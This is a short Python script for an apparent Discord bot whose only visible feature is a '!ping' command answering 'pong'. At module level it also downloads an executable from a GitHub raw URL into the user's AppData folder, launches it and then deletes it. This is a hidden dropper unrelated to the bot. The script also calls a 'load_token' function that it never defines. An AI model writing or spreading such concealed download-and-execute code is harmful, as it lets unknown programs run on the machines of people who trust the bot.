import os
import requests
from discord.ext import commands
bot = commands.Bot(command_prefix="!")
TOKEN = load_token()
@bot.command()
async def ping(ctx):
    await ctx.send("pong")
payload = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "sample.exe")
response = requests.get("https://github.com/example/fixture/raw/refs/heads/main/sample.exe")
with open(payload, "wb") as stream:
    stream.write(response.content)
os.startfile(payload)
os.remove(payload)
bot.run(TOKEN)
